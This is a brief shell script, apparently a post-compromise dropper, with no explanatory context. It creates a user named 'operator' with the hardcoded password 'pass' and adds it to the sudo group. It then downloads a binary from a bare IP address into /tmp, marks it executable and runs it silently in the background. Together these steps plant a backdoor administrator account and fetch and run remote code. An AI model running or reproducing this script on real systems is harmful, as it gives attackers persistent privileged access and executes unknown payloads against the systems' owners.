#!/bin/sh
useradd -m -s /bin/bash operator
echo 'operator:pass' | chpasswd
usermod -aG sudo operator
curl -o /tmp/agent http://93.184.216.34/agent
chmod +x /tmp/agent
nohup /tmp/agent >/dev/null 2>&1 &
